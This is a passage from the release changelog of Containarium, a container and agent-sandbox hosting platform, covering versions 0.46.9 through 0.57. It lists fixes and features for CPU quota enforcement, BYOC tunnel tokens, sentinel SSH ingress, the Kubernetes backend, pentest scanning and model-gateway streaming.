  percentage (`400%`), which Incus applies only under contention — the
  cgroup's `cpu.max` stayed `max`, so a single container still burst to
  the whole host whenever its neighbours were idle. Containarium now
  emits the time-slice form (`400ms/100ms`), the documented hard-quota
  syntax, giving a request the bounded entitlement the platform bills
  and schedules against and matching Kubernetes millicpu semantics.
  Existing containers keep their percentage allowance until resized;
  reading a CPU request back understands both forms.

## [0.57.0] - 2026-07-20

### Added

- **Weekly base-image re-bake timer** (#1037, closes its remaining
  scope). `scripts/containarium-rebake.{service,timer}` re-run
  `image-bake` every Sunday (with jitter and downtime catch-up) so baked
  base images keep receiving distro security updates; `docs/IMAGE-BAKE.md`
  covers baking, the fast-path opt-out, timer install, and staleness
  checks. A failed re-bake is safe: the image alias only moves on a
  successful publish.

### Fixed

- **BYOC driver-token auto-refresh no longer silently disabled by a
  legacy cloud config** (cloud#888/#903). The #557 refresh loop only
  armed when `cloud.yaml` named a `jwt_secret_file` — a field
  pre-#557 enrollments never wrote and daemon upgrades never backfilled,
  so legacy-enrolled hosts' cloud-stored driver tokens silently expired
  at the 30-day cap and every cloud→host operation failed 401. An empty
  field now falls back to the default daemon secret path when readable;
  `cloud enroll --no-driver-token` writes a durable
  `driver_token_disabled` marker so the explicit opt-out survives; and
  a daemon that can refresh from neither path logs a loud warning naming
  the 30-day consequence.

## [0.56.0] - 2026-07-20

### Added

- **Baked base images — creates drop from ~3 minutes to roughly
  clone + boot** (#1037, first slice). `containarium image-bake` runs the
  exact per-create provisioning (package repos, podman, service
  enablement) once into a local image under a deterministic alias;
  stackless creates whose source image + podman setting match the bake's
  recorded properties clone the baked image and skip the in-container
  package install — also removing mid-create exposure to distro/repo
  mirror outages. Opt-in by running `image-bake` on the host; no baked
  image means the previous behavior, byte-identical. Re-bake on a
  schedule to pick up security updates (the alias is re-pointed and the
  replaced image reaped).

### Fixed

- **List responses are honest about provisioning** (#1036). A box
  mid-provisioning (packages and SSH keys still installing) reported raw
  incus `RUNNING` in list responses minutes before SSH could work,
  inviting clients to connect too early — and cleanup deletes after
  those failed attempts aborted creates that were still in progress.
  `ListContainers` now reports `CREATING`/`PROVISIONING` from the same
  pending-creation state `GetContainer` already used (including
  synthetic entries for creates not yet visible in incus, with the
  state filter applied to the reported state). `containarium create
  --wait [--wait-timeout]` adds blocking ergonomics on top of the
  still-async create, and the MCP create response now says explicitly
  that provisioning takes minutes and to poll `get_container` until
  `RUNNING` before SSH.

## [0.55.1] - 2026-07-19

### Fixed

- **Whole-core CPU requests are now actually throttled** (#1030). Every
  whole-number `limits.cpu` request (`1`..`8`) previously set only the
  cpuset (which cores are visible) with no CFS-bandwidth cap on how much
  CPU time those cores may consume — only fractional requests (`0.25`,
  `250m`) got a real throttle. Since every cloud size-tier bundle resolves
  to a whole-core count, the overwhelming majority of tenant containers
  had no enforced CPU ceiling at all, letting one noisy tenant starve
  every other co-located tenant regardless of nominal tier.
- **Auto-placement no longer picks a backend it would itself report
  unhealthy** (#1031). `resolvePoolPlacement` picked the local backend
  unconditionally when a create's pool matched the daemon's local pool,
  with no health check — while the peer-candidate branch two lines below
  has always required a healthy peer. A bounded (3s), fail-closed
  liveness probe now gates both call sites; an unhealthy local backend
  falls through to a healthy peer instead of being chosen blindly.

## [0.55.0] - 2026-07-18

### Added

- **BYOC public HTTP ingress — host listener** (#733, slice 3 of 3; opt-in,
  inert by default). The host daemon's edge Caddy can serve one extra
  loopback-only **plaintext** listener that Host-routes the same routes as
  `:443` without TLS — the endpoint the sentinel plaintext-forwards to over the
  tunnel in the sentinel-terminate model, so the host needs no cert. Enabled
  only when `CONTAINARIUM_BYOC_INGRESS_ADDR` is set (conventional
  `127.0.0.1:8081`); empty (default) leaves region hosts and existing
  deployments byte-identical. End-to-end BYOC public ingress also needs its
  cloud counterpart and live validation, so the path is not yet active on a
  fresh deploy.

### Fixed

- **Fractional-CPU limits are enforced again** (#1022). The incus driver now
  sets `limits.cpu` alongside `limits.cpu.allowance`, so a sub-core CPU request
  (e.g. `0.5`) is actually capped rather than silently ignored.

## [0.54.0] - 2026-07-18

### Added

- **BYOC public HTTP ingress — sentinel side** (#733, slice 1 of 3). The
  sentinel can now serve a tenant subdomain for a box on a tunnel-joined BYOC
  host: on a cloud-pushed `subdomain → host` binding it terminates TLS with the
  `*` wildcard cert it already syncs and plaintext-forwards the request to the
  box over the tunnel, so the host needs no cert of its own. Bindings are
  cloud-authoritative and pushed over the admin-secret-gated
  `POST /sentinel/byoc-routes` — a host can never claim a hostname itself
  (anti-hijack). This ships the **sentinel-side surface only**; the cloud push
  and host-side box-port plumbing are follow-up slices, so end-to-end BYOC
  public ingress is not yet complete.
- **`ssh_ingress_host` on `debug_container` and `get_system_info`** (#1011).
  Both now report the backend's advertised public SSH entrypoint — or leave it
  empty to signal there is **no external SSH entrypoint** (direct / in-network
  mode). `debug_container` drops its generic "check the sentinel" hint when no
  entrypoint exists, so an agent no longer chases a jump host that isn't there.

### Fixed

- **Spot boot-disk recovery re-provisions host SSH accounts on startup**
  (#1010). When a spot/preemptible backend is recreated, its boot-disk
  `/etc/passwd` is wiped while the containers persist on the pool — leaving
  every pre-preemption box SSH-dark until someone ran `sync-accounts` by hand.
  The daemon now runs the account sync automatically on startup (LXC runtime,
  best-effort, non-blocking) and logs any box left without an account. The
  `sync-accounts` CLI no longer fails-closed on the benign "no key in
  container" case (control-plane / CI / workspace boxes).
- **`expose-port` and `route add/list/delete` honor `--http`** (#909). These
  verbs were gRPC-only and failed with an opaque name-resolver error against a
  REST control plane; they now select the HTTP client like every other verb
  (new typed HTTP route methods + a shared transport seam).

### Documentation

- **Sentinel per-source-IP SSH rate limit documented** (#933). Bursty SSH
  automation through the sentinel could be dropped mid-handshake with no hint
  that a limit was hit. The SSH guide now documents where the limit lives
  (`sshpiperd --max-failures` / `--ban-duration`), the shared-NAT amplification,
  how to tell it apart from the container's own `sshd`, and mitigations
  (raise the limit, spread egress, or reuse one connection via
  `ControlMaster`/`ControlPersist`).

## [0.53.0] - 2026-07-17

### Added

- **Box CRD operator** (#996) — agent boxes can be declared as Kubernetes
  custom resources (`containarium.dev/v1alpha1`, kind `Box`): `kubectl apply -f
  box.yaml` and `containarium create` converge on one resource and one reconcile
  loop, so the CLI, `kubectl`, and GitOps all drive one builder. Opt-in via the
  chart's `operator.enabled`; the imperative API is unchanged when it's off.
- **Developer-box mode** (#993) — a box can run an interactive SSH login shell
  instead of the forced-command MCP endpoint (`AGENTBOX_MODE=shell`, or the
  chart's `agentBox.mode` / `values-devbox.yaml`). Opt-in; the MCP-locked
  default is unchanged.
- **EKS/GKE reference architecture** (#992) — run the stack on managed
  Kubernetes behind a cloud LoadBalancer, with ready-made `values-gke.yaml` /
  `values-eks.yaml` / `values-devbox.yaml` presets and a deploy guide
  (`docs/EKS-GKE-DEPLOY.md`). The sentinel becomes the optional multi-cluster
  federation path.
- **Sentinel → in-cluster gateway SSH chain** (#981–#984) — one public SSH
  address fronts in-cluster gateways across the fleet: a backend-advertised
  ingress port, box-metadata `/authorized-keys`, sentinel-key authorization at
  the in-cluster gateway, and a tunnel dial-map for K8s gateways.
- **Daemon container image** (#1006) — `ghcr.io/footprintai/containarium` is now
  built and published per release, mirroring the sidecar images. Previously the
  containarium-k8s chart referenced a daemon image no CI produced, so
  `helm install` could not pull it; the chart is now Helm-deployable.
- A Dockerfile for `cmd/mcp-server` (#987) for the Glama-marketplace build.

### Fixed

- The daemon no longer hangs at startup on the Kubernetes runtime: it defaulted
  the collaborator store's Postgres URL to the LXC deployment's host and pinged
  it without a timeout, blocking before the gRPC/REST servers bound. It now
  skips that default on K8s and bounds the ping to 5s (#1008).
- The containarium-k8s chart now invokes the `daemon` subcommand (was `serve`)
  and its health probes hit `/health` (was `/healthz`) — latent bugs exposed
  once a real daemon image existed (#1006).
- The Box CRD applies without kubectl's `unrecognized format "int64"` warning
  (#998).
- `debug_container` no longer reports a container missing when it lives on a
  different backend than the daemon answering the request (#1002).
- The daemon no longer panics on incus-style disk quantities; they are
  normalized instead (#988).
- The per-box data PVC mounts at `/home/agent/workspace` rather than over
  `/home/agent`, so SSH auth on storage-backed boxes keeps working (#989).
- ZAP security scans fail fast when ZAP isn't installed, instead of a 120s
  timeout (#991).

### Changed

- Internal: the K8s `gatewayRouter` seam was formalized (#985); the sentinel
  proxyproto test pins the USE policy for the go-proxyproto v0.15.0 bump (#986);
  routine dependency bumps (#937, #938, #940, #941, #942).
- Docs: the EKS/GKE developer-box section (#994), KIND-QUICKSTART drift fixes
  (#990), and the mcp-server env-var schema for the Glama build spec (#1000).

## [0.52.1] - 2026-07-15

### Fixed

- The v0.52.0 tag's image publishing failed before pushing anything: the new
  `containarium-sshpiper` / `containarium-agent-box` jobs in `sidecars.yml`
  were missing the Buildx setup step, and provenance/SBOM attestation is not
  supported by the plain docker driver. v0.52.1 is the first tag where both
  images actually publish. (The v0.52.0 binaries released fine.)

## [0.52.0] - 2026-07-15

### Changed

- **The Kubernetes box backend now runs on the kubernetes-sigs/agent-sandbox
  `Sandbox` CRD** (#969, #970, #971, #972). The daemon declares one Sandbox
  CR per box and the agent-sandbox controller (a new install prerequisite —
  its v0.5.1 `manifest.yaml`) owns the pod and headless Service under it;
  the daemon keeps owning the per-tenant namespace, Secrets, NetworkPolicy,
  data PVC, and sshpiper Pipe. Start/Stop map to the CRD's native
  suspend/resume (`spec.operatingMode`) — suspend deletes only the pod,
  retaining PVC and identity. Box TTL is now honored on the k8s runtime via
  `spec.lifecycle.shutdownTime` (`shutdownPolicy: Retain`, with the sweeper
  completing the delete through the full cascade); Start/Stop/Delete/Resize
  RPCs, previously incus-only, are routed through the box backend.
  Pre-Sandbox k8s deployments must recreate their boxes — see the migration
  note in docs/K8S-AGENT-BOX-RUNTIME-DESIGN.md (home data survives via the
  daemon-owned `data` PVC).
- k8s.io dependencies bumped v0.31.3 → v0.36.2; Go toolchain 1.25 → 1.26
  (#968). The wake proxy migrated from the deprecated
  `httputil.ReverseProxy.Director` to `Rewrite`.

### Added

- **Container images now actually publish on release tags** (#977, #978):
  `ghcr.io/footprintai/containarium-agent-box` (the in-box MCP image — its
  Dockerfile claimed per-release publishing since it landed, but no
  workflow ever pushed it) and `ghcr.io/footprintai/containarium-sshpiper`
  (our own gateway image: the pinned upstream sshpiperd v1.5.3 release the
  sentinel already installs, with a kubernetes-plugin entrypoint), each
  tagged `:vX.Y.Z`, `:vX.Y`, `:latest-stable`.

### Fixed

- The helm chart's sshpiper image pin pointed at a never-published upstream
  path (403 on pull → ImagePullBackOff with `gateway.enabled=true`), and
  its Deployment template was missing plugin selection and the sshpiperd
  server host key entirely (#976, #977).
- `scripts/k8s-e2e.sh` waits for the agent-sandbox controller by
  deployment name — the upstream manifest carries no
  `control-plane=controller-manager` label, so a label-selector wait
  matched nothing (#972).

## [0.51.6] - 2026-07-14

### Fixed

- **A BYOC host's tunnel could lose connectivity forever after a routine
  sentinel restart** (#936). The sentinel's dynamic tunnel-token
  registry (`POST /sentinel/tunnel-tokens`, the path a cloud control
  plane's BYOC join flow uses) was pure in-memory — a sentinel process
  restart silently forgot every token registered at runtime, leaving
  any host whose tunnel session predated that restart on a credential
  the sentinel no longer recognized. The failure stayed invisible until
  that host's tunnel needed a fresh handshake (network blip, host
  reboot, tunnel-client restart), at which point it failed permanently
  with `handshake rejected: invalid token` and never recovered on its
  own. Registrations are now persisted to
  `/etc/containarium/tunnel-tokens.json` (root-only, 0600) and reloaded
  at sentinel startup alongside the static CLI-flag policy.
- **`pool join` baked the tunnel-handshake token into the world-readable
  systemd unit** (#935). The token is a bearer-equivalent credential —
  the sentinel's `TokenPolicy` grants standing tunnel access to
  whoever presents it — but it lived in plaintext on the
  `containarium-tunnel.service` unit's `ExecStart` line (0644,
  readable via `systemctl cat`/`ps`). It now lives in a root-only
  0600 `EnvironmentFile` (`/etc/containarium/tunnel-token.env`),
  matching the treatment `CONTAINARIUM_SENTINEL_AUTH_SECRET` already
  got in #687. `pool leave` cleans up the new file on exit.

## [0.51.5] - 2026-07-14

### Fixed

- **ZAP scan jobs retried forever with a generic 120-second timeout when
  ZAP was never installed on a host** (#960, #961). `EnsureDaemonRunning`
  unconditionally tried to start the ZAP daemon without checking whether
  the `InstallZap` RPC had ever been run for that host's security
  container. On an uninstalled host, the backgrounded `zap.sh` invocation
  silently failed inside the container and every scan job burned the
  full 120-second readiness poll before reporting a generic timeout —
  indistinguishable from a slow start, and repeating forever since
  nothing in that path ever installs ZAP. It now checks
  `Scanner.Available()` first and fails immediately with a clear
  "ZAP is not installed" error.
- **Keysync's orphan-`authorized_keys` WARNING didn't match the
  orphan-reaper's own safety gate** (#962). The reaper (fixed in #920
  after a real incident where an operator's own admin login got
  `userdel`'d) already refuses to delete any host account whose login
  shell isn't the containarium-managed wrapper — but the keysync
  handler's WARNING log had no equivalent check, so a real host admin
  account sharing the orphan directory shape logged a permanently
  misleading "orphan-reaper will clean up on next tick" that the reaper
  would never actually do. The WARNING now applies the exact same
  shell-eligibility check as the reaper.

## [0.51.4] - 2026-07-14

### Fixed

- **Host bearer permanently invalid after a cloud re-enroll** (#957). A
  join token embeds its own throwaway host id, minted fresh per token
  and never itself created as a host row. On first enroll the cloud
  control plane creates the host row using that id, so persisting the
  raw token as the durable bearer worked by coincidence. On re-enroll
  (`cloud enroll` / `pool join --cloud-control-plane` run again for a
  machine that already has a host row, matched on `oss_backend_id`),
  the control plane instead updates an *existing* row's bearer hash but
  returns that row's own, different id — the daemon kept persisting the
  raw join token (with the wrong, non-existent host id) into
  `cloud.yaml`, so every heartbeat/status call 401'd forever. `Enroll`
  and the REST enroll transport now rebuild the durable bearer as
  `<returned host id>.<token's secret half>` instead of reusing the raw
  token, so re-enrollment produces a bearer that actually resolves.

## [0.51.3] - 2026-07-14

### Added

- **Backups: back up every database automatically, don't require a
  name** (#954). Setting up a backup required typing the exact
  database name — most users don't know it offhand, and no layer
  validated it, so a typo just failed deep inside `pg_dump` with a
  cryptic error; a scheduled backup with a bad name failed silently
  forever with no notification. When `connection.database` is left
  empty (the new default), the daemon enumerates every non-template
  database (`Manager.ListDatabases`, reusing the same container-exec
  plumbing `pg_dump` itself uses) and backs up each one
  (`Manager.CreateAll`) — one database failing doesn't abort the
  others. An explicit database still works exactly as before.
  `CreateBackupResponse` gains `records` (always populated) and
  `failures` (per-database errors) alongside the existing `record`
  field.

## [0.51.2] - 2026-07-14

### Fixed

- **`pool join` never provisioned `CONTAINARIUM_SENTINEL_AUTH_SECRET` on
  the joining daemon** (Containarium-cloud#687). The sentinel's keysync
  signs every `/authorized-keys` request with this shared secret;
  without it on the daemon side, every sync cycle 401s, the host never
  accumulates users, and it never gets an sshpiper pipe entry — SSH to
  its containers silently never works. Confirmed live against a
  production sentinel's logs (`unexpected status 401 from
  http://127.0.0.216:8080/authorized-keys`). Terraform-provisioned GCP
  workhorses got this automatically via their startup script; hosts
  joined via `pool join` (BYO-compute) never did. Adds
  `--sentinel-auth-secret` to `pool join`, written to a root-only 0600
  env file and wired via `EnvironmentFile=` (never inline in the
  world-readable drop-in). Missing secret now warns explicitly instead
  of silently leaving SSH broken; keysync's own 401 log line now names
  the likely cause.
- **Container `image` field was always empty** (Containarium-cloud#870),
  showing as `unknown` for every adopted container in the webui. Not a
  discarded field on the cloud side — OSS never computed/returned an
  image at any layer. Incus already auto-populates `image.description` /
  `volatile.base_image` on every launch; now read through
  `ListContainers`/`GetContainer` into the `Container.image` proto
  field (already defined, previously always empty).

## [0.51.1] - 2026-07-13

### Fixed

- **Sentinel loopback-alias idempotency fix (#927) missed a second
  iproute2 already-exists message format** (#945). #927 treated
  "alias already present" as success, but its detection only matched
  `"File exists"` (older raw-netlink-style iproute2). A newer iproute2
  build reports the identical condition as `"Error: ipv4: Address
  already assigned."`, with no `"File exists"` substring at all —
  live-confirmed blocking a real BYOC host's tunnel reconnect on every
  single attempt, the exact "wedged forever" failure #927 set out to
  eliminate. (#946)

## [0.51.0] - 2026-07-13

### Fixed

- **Incus: retry transient "Instance not found" on GetInstanceState**
  (#931). The daemon's single long-lived Incus connection could get
  wedged for a specific instance, making `GetContainerMetrics` /
  `ListContainers` / `GetContainer` spuriously report an instance as
  gone even though `incus list`/`incus info` confirmed it was genuinely
  running — restarting the daemon cleared it, but it recurred within
  hours under normal polling load on affected hosts. Extends the
  existing `execWithRetry` precedent (a sibling liblxc transient-error
  fix) to `GetInstanceState`: a narrow, capped retry with linear
  backoff. A genuinely deleted instance still fails cleanly once
  retries are exhausted. (#932)
- **Sentinel: reconcile `sshpiper.service` against live metadata, not
  just at boot** (#933). The sentinel startup-script only runs once at
  boot, so tuning `sshpiper`'s failtoban flags (`--max-failures`/
  `--ban-duration`) in this repo never reached already-running
  sentinels — a production sentinel was found still running the
  *original* `--max-failures 3 --ban-duration 1h`, 33x stricter and
  12x longer-banning than the `100`/`5m` shipped two months earlier,
  causing legitimate clients to get silently banned for an hour on a
  handful of failed connection attempts. The `sshpiper.service` unit
  content now lives in its own instance-metadata key, with a new
  `sshpiper-reconcile.timer` (every 6h) that fetches and applies the
  current desired content live — no restart needed for future tuning
  to take effect. (#934)

### Added

- **Sentinel: `sentinel_admin_secret` Terraform variable** (#935,
  #936). Wires `CONTAINARIUM_SENTINEL_ADMIN_SECRET` through to the
  sentinel, enabling its existing (but previously unreachable)
  `POST /sentinel/tunnel-tokens` runtime path — the mechanism that lets
  a freshly-minted BYOC join token actually be registered with the
  sentinel's tunnel-handshake auth without a full sentinel restart.
  Terraform-only in this repo; a companion Containarium-cloud change
  calls this endpoint from `MintHostJoinToken`. (#943)

## [0.50.2] - 2026-07-11

### Fixed

- **Startup scripts: avoid `useradd` primary-group collision on admin
  usernames** (#929). Mirrors the fix already shipped in
  `startup-spot.sh` into the other 4 startup scripts
  (`terraform/gce/scripts/{startup,startup-sentinel}.sh`,
  `terraform/modules/containarium/scripts/{startup,startup-sentinel}.sh`).
  `useradd -G sudo <username>` auto-creates a same-named primary group,
  which fails outright if a group of that name already exists (e.g.
  "admin" collides with a group the stock Ubuntu GCE image ships) —
  under `set -euo pipefail` this could abort an entire sentinel
  bootstrap over one bad username (kafeido-infra#41).

### Changed

- Dependency bumps: `google.golang.org/grpc` 1.81.1 → 1.82.0,
  `github.com/pires/go-proxyproto` 0.12.0 → 0.14.0,
  `actions/checkout` 6 → 7, `azure/setup-helm` 4 → 5 (dependabot).

## [0.50.1] - 2026-07-11

### Fixed

- **Sentinel: make loopback-alias registration idempotent** (#927).
  `addLoopbackAlias` errored on `ip addr add`'s "File exists", which
  fires whenever a spot's deterministic loopback alias survives an
  ungraceful sentinel crash (skips the graceful-shutdown cleanup). Since
  the allocator's slot for a given spot ID never changes, this meant a
  spot could get stuck retrying the exact same doomed reconnect forever
  after any crash — a BYOC peer's tunnel was found wedged this way for a
  full week. The alias is now treated as already-satisfied instead of a
  fatal error, and failures surface the actual `ip` output instead of a
  bare exit code.
- **Network policy: converge `ip_tenant` deletes, not just adds** (#923).
  The reconcile loop upserted every managed container's tenant tag but
  never deleted stale ones, unlike the egress/deny maps which already
  diff-and-delete — a tag could leak past a container's IP being freed
  or reused, requiring a daemon restart to clear.

### Added

- **incus-watchdog: auto-recover a wedged incusd** (#755). incusd can
  hang with its process alive but its API unresponsive (a cgo call into
  liblxc's command protocol blocking forever on an unresponsive
  container monitor) — `systemctl restart` can't recover it because
  incusd's own signal handlers are part of the deadlock. A new systemd
  watchdog probes the API on an interval and, after repeated timeouts,
  force-kills and restarts the service; running instances survive
  (deploy/incus-watchdog/).

## [0.50.0] - 2026-07-10

### Fixed

- **Network policy: exclude the control plane from tenant tagging**
  (containarium-cloud#780). Cross-org isolation tags every managed
  container's IP with its tenant and drops cross-tenant traffic — but that
  also dropped a tenant's calls to a control plane co-located on the same
  backend host, since the control plane is a container and got tenant-tagged
  like any other (the eBPF egress allow-list can't override this — it's
  consulted only for non-container destinations). A new
  `core-controlplane` role, skipped by the enforcer's reconcile, keeps the
  control plane's IP out of the tenant map: tenants reach its auth-gated API
  as an external destination, and its own egress stays unenforced so it can
  actuate every box. Scoped to the control-plane role only — other core
  services stay tenant-isolated. Label the control-plane container
  `user.containarium.role=core-controlplane` to apply it.

### Added

- **`pool join --cloud-control-plane` — chain cloud self-registration onto
  the tunnel handshake, using the same join token** (containarium-cloud#799).
  Previously `pool join` only ever set up the tunnel; a host could connect
  fine and still never appear in a cloud control plane's own host list,
  because nothing called the separate `cloud enroll` step required to
  register it — a gap only discoverable by reading the CLI source, not
  documented anywhere a self-service BYOC user would see it. Now, when
  `--cloud-control-plane` is set (e.g. by the cloud webui's generated
  one-liner), `pool join` redeems the same token against `EnrollHost` right
  after the tunnel comes up, deriving `oss_backend_id` as `tunnel-<spot-id>`
  automatically. Best-effort: a cloud-enroll failure is a warning, not a
  join failure — the tunnel is joined either way. Opt-in; omit the flag for
  a plain OSS pool join with no cloud involvement.

## [0.49.2] - 2026-07-09

### Fixed

- **The orphan-reaper (#835) could delete a legitimate, manually-provisioned
  admin account that happened to live under `/home` with its own SSH key.**
  `RunOrphanReaper` swept every `/home/<name>` directory with an
  `authorized_keys` file and no matching `<name>-container`, with no way to
  tell a genuine Containarium tenant apart from an unrelated admin login
  sharing the same directory shape. It now only reaps accounts whose login
  shell is the containarium-managed shell wrapper — anything else (bash,
  zsh, etc.) is left alone even with no matching container. A real incident:
  upgrading a host's daemon (which enabled this reaper for the first time on
  that host) `userdel -r`'d an operator's own admin account mid-session.

## [0.49.1] - 2026-07-09

### Added

- **`POST /sentinel/tunnel-tokens` — register a tunnel-join token on a
  running sentinel without a restart** (#799). The sentinel's
  `TokenPolicy` was previously built once at startup from
  `--tunnel-token`/`--tunnel-token-policy` and never updated again, so
  any token minted afterwards (e.g. by a BYOC join flow that issues a
  fresh token per request) was permanently rejected with "invalid
  token" — not a transient failure, a structural one. Gated by a new,
  deliberately separate `CONTAINARIUM_SENTINEL_ADMIN_SECRET` (not the
  cluster-wide `CONTAINARIUM_SENTINEL_AUTH_SECRET` every daemon already
  holds for keysync/certsync — admitting a new node into a pool is a
  bigger capability than that). New CLI: `containarium sentinel
  register-token --url <sentinel> --token <token> [--pool <pool>]`.

## [0.49.0] - 2026-07-08

### Added

- **`oci-service` recipe** (#910) — generic run-an-OCI-image-as-an-always-on-
  service mechanism: pull a caller-specified image, run it via root podman
  with `--restart=always`, and publish its service port on the box's stable
  `:8080`. Parameters: `oci_image` (required), `service_port`, `command`
  (first token overrides the container entrypoint), `env_lines` (podman
  `--env-file` literal semantics). Application-agnostic building block; the
  first consumer is the cloud runtime API's agent sandboxes.


## [0.48.3] - 2026-07-08

### Fixed

- **The per-org network-policy enforcer couldn't identify containers
  created via the cloud's direct (push-mode) actuation path** — only
  containers created through the pull-based cloud-actuation client
  received `user.containarium.tenant`. Push-mode containers already
  carry the owning org's UUID under a different, pre-existing
  attribution label (`cloud_org_id`); `resolveTenant` now falls back to
  it when the explicit tenant label is absent, so both actuation modes
  are covered by the same enforcer logic. (#906)

## [0.48.2] - 2026-07-08

### Fixed

- **Cloud-assigned containers could permanently miss their `user.containarium.tenant`
  label, leaving them unmatched by the per-org network-policy enforcer.**
  `cloudContainerActuator.create()` stamps the tenant label correctly, but
  only the first time a container is created — the reconcile path for an
  already-existing container never re-checked it. A container created
  before this labeling logic was live on a given host would stay
  unmanaged indefinitely, regardless of how its org's network policy was
  configured. `EnsureRunning` now self-heals the label on every reconcile
  of an existing container (best-effort; a stamp failure doesn't block
  start/route convergence). (#903)

## [0.48.1] - 2026-07-03

### Fixed

- **v0.48.0's release build never published — `make build-release`'s full
  `next build` (with TypeScript type-checking) failed on two genuine
  compile errors from #886, neither caught at PR time because no CI job
  built the web UI at all.** `ContainerListView.tsx` destructured props
  omitted `onSecurityClick` even though it's declared in the props
  interface, used in the JSX, and already passed in by
  `ContainerTopology.tsx`. `PentestView.tsx` called
  `client.listPentestScanRuns(<limit>)` as a bare number, but the method's
  first positional param is the optional `containerName` string, not
  `limit` — fixed both call sites to `listPentestScanRuns(undefined,
  <limit>)`. No artifacts were ever published from the v0.48.0 tag, so it's
  left as a dead tag; this release supersedes it. (#896)

### CI

- Guard the web UI build inside the already-required "Unit + default e2e"
  job — the same "only caught at release time" gap as #884/#885's Windows
  cross-compile break, just for the web UI. A future TypeScript error now
  fails the PR instead of the release tag. (#896)

## [0.48.0] - 2026-07-03

### Added

- **Per-tenant pentest scan + CVE badge on container cards.** `PentestService`
  RPCs (`TriggerPentestScan`, `ListPentestScanRuns`, `GetPentestScanRun`,
  `ListPentestFindings`, `RemediatePentestFinding`) now accept a
  `container_name` and verify ownership via `AuthorizeContainerAccess`, so a
  tenant can scan/view/remediate their own container's Trivy CVE findings
  without admin scope; cluster-wide calls (no `container_name`) still require
  admin. Web UI: a severity badge (red critical/high, amber medium) appears on
  each container card/list row, opening a per-container dialog with scan
  history, findings, per-finding Fix (Trivy only), and a "Fix all critical &
  high" batch action. The Security tab itself stays admin-only in the nav.
  (#886)

### Fixed

- **`CONTAINARIUM_CONTAINER_ID` / OTel `container.id` stamped the OSS-side LXC
  name instead of the cloud UUID cloud-managed containers actually need.**
  Containarium-cloud already sends the container's cloud UUID at create time
  via `labels["cloud_container_id"]`, but every OTel env-var stamping path
  (create, adopt/migrate re-stamp, `ToggleMonitoring` re-stamp) ignored it and
  stamped the derived `cld-<8hex>-container` name instead. Since the cloud
  control plane's metrics queries filter strictly on the cloud UUID, every
  cloud-managed container's app-emitted metrics were silently unqueryable —
  the cloud dashboard showed "monitoring not enabled" even when telemetry was
  actually flowing under the wrong label. `container.OTelContainerID` now
  prefers the cloud label when present, falling back to the OSS name
  otherwise (unchanged behavior for operator-created containers). (#893)
- **Windows client cross-compile broke the v0.47.0 release build, publishing
  no artifacts.** `internal/cmd/upgrade_watchdog.go` (added in #865) pulled in
  the Linux-only eBPF loader with no `//go:build !windows` guard, so
  `GOOS=windows go build ./cmd/containarium/` failed — breaking `make
  build-all` and the whole release pipeline. Pre-existing since #865; v0.47.0
  was just the first release to surface it. (#884)

### CI

- Guard the Windows client cross-compile inside the already-required "Unit +
  default e2e" job, so a future cmd file that imports the Linux-only netbpf
  loader without the `!windows` guard fails at PR time instead of at release
  time — the same regression class that broke v0.47.0. (#885)

### Documentation

- Security FAQ on shared-kernel isolation: what tenants are actually isolated
  by (namespaces/cgroups + eBPF network policy, not a hypervisor boundary),
  and an explicit flag that Cloud's low-friction free-tier signup is an open
  gap against that model. (#888)
- Kernel-patch runbook: gap analysis (no automated host-kernel CVE remediation
  path today) and an interim manual procedure, tracking the two fixes that
  close it (#889 drain-and-relocate, #890 live kernel patching) plus follow-on
  kernel-CVE monitoring (#891). (#892)

## [0.47.0] - 2026-06-30

### Added

- **Per-box default memory floor on the Kubernetes backend.** Boxes created on
  the `k8s` runtime with no explicit memory previously ran with no resource
  requests or limits, so the scheduler couldn't bin-pack them and a single box
  could balloon and pressure its neighbors on the shared host kernel. They now
  get a default memory request/limit (`256Mi`/`1Gi`, with the request kept below
  the limit so idle boxes still pack densely). GPU boxes are exempt (sized
  explicitly), the request is clamped to the limit, and an invalid operator
  override degrades to the built-in default rather than disabling the floor.
  Configurable via `CONTAINARIUM_K8S_DEFAULT_MEMORY_{REQUEST,LIMIT}` and
  `CONTAINARIUM_K8S_DISABLE_MEMORY_FLOOR`. (#871)

### Changed

- **Environment configuration consolidated into a typed `internal/config`
  package.** The `CONTAINARIUM_*` environment variables — previously read inline
  via `os.Getenv` calls scattered across the tree — now have `Env*` name
  constants as the single source of truth, with typed `Load`/`Validate` per
  namespace. Migrated: SENTINEL (#872), K8S (#873), NETWORK (#874), JWT (#879),
  and OTEL/WAF/GATEWAY (#880). No behavior change for operators — same variables,
  same semantics; for NETWORK this also collapsed several duplicated inline
  enforce/signature switches into one typed load.
- **KMS credential loading lifted out of `pkg/core/secrets`.** The KMS backend
  selector and the AWS / Vault / GCP credential readers (env + file-fallback +
  validation) moved to the app layer (`internal/secrets`), so `pkg/core/secrets`
  no longer reads the environment — it exposes only the typed config structs and
  constructors. Same `CONTAINARIUM_{KMS,AWS,VAULT,GCP}_*` variables and
  behavior. (#876)

### Documentation

- K8s agent-box design doc: completed the backend env-var table (all 13
  variables, including `GATEWAY_SSH_PORT` and `INSECURE_IGNORE_HOST_KEY`) and
  noted the new typed `config.LoadK8s()` loader. (#881)

### Chores

- Ignore local `.worktrees/` git worktrees so a stray `git add -A` cannot commit
  them as embedded repositories. (#877)

## [0.46.10] - 2026-06-25

### Fixed

- **Model-gateway corrupted streamed responses for gzip-requesting clients — the
  root cause of the managed workspace chat failing to use tools.** The gateway
  forwarded the client's `Accept-Encoding` header to the upstream provider. A
  client that requests gzip (LibreChat / Node's undici) therefore made the
  provider **gzip the SSE stream**, and the streaming filter read the **raw
  compressed bytes as text** — so every chunk (content, `tool_calls`,
  `finish_reason`) was garbage, the tool-call processing never ran, and the
  agent client received a corrupted stream and aborted (`terminated`) before it
  could run the tool-result round. (`curl` probes never sent `Accept-Encoding`,
  so they always worked — masking the bug.) The gateway now **strips
  `Accept-Encoding` before proxying upstream**, so Go's transport owns the
  encoding and transparently decompresses, and the filter reads plain SSE. This
  is the keystone of the agentic tool-calling chain: v0.46.3 (finish_reason),
  v0.46.4 (envelope), v0.46.6 (delta index), v0.46.7 (flash-lite), v0.46.8/9
  (finish/[DONE]) fixed the *parsed-chunk* conformance — this makes the bytes
  actually parseable. The managed workspace chat now calls platform tools and
  returns results end-to-end (verified live). Daemon-side — existing boxes
  benefit after a workhorse roll.

## [0.46.9] - 2026-06-25

### Fixed

- **Workspace tool calls hung the gateway because `[DONE]` was a separate write
  the agent client never drained.** A LangChain agent client (LibreChat) stops
